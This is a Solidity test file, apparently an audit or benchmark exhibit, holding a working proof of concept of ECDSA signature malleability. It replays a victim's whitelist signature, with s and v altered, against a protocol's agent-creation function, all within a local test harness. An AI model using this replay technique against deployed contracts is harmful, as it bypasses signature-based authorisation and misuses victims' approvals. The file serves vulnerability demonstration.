// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_9017_L03_r3 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_9017_L03_r3 is ExhibitHarness {
    uint256 private constant SECP256K1_N =
        0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function malleate(bytes memory sig) private pure returns (bytes memory) {
        require(sig.length == 65, "bad sig length");
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        uint256 s2 = SECP256K1_N - uint256(s);
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, bytes32(s2), v2);
    }

    function setupWhitelist() private returns (SimpleNFT_9017_L03_r3 nft) {
        address victim = vm.addr(0xA11CE);
        nft = new SimpleNFT_9017_L03_r3();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        blueprint.addWhitelistAddress(victim);
    }

    function firstCall(bytes32 pid, string memory prop, string memory url, bytes memory sig) private {
        vm.prank(address(0xCAFE));
        blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, dummyAddress, url, 1, sig);
    }

    function replay(bytes32 pid, string memory prop, string memory url, bytes memory twin) private returns (bool) {
        vm.prank(address(0xBEEF));
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
                pid, prop, dummyAddress, url, 1, twin
            )
        );
        return ok;
    }

    function exploit() internal override {
        address victim = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(address(0xBEEF));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        setupWhitelist();

        bytes32 pid = bytes32(uint256(0x123456));
        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        (bytes memory sig, address signer) = generateSignature(pid, prop, url);
        require(signer == victim, "signer mismatch");

        firstCall(pid, prop, url, sig);

        bytes memory twin = malleate(sig);
        bool ok = replay(pid, prop, url, twin);

        assertTrue(ok, "malleable twin replay did not succeed");
    }
}
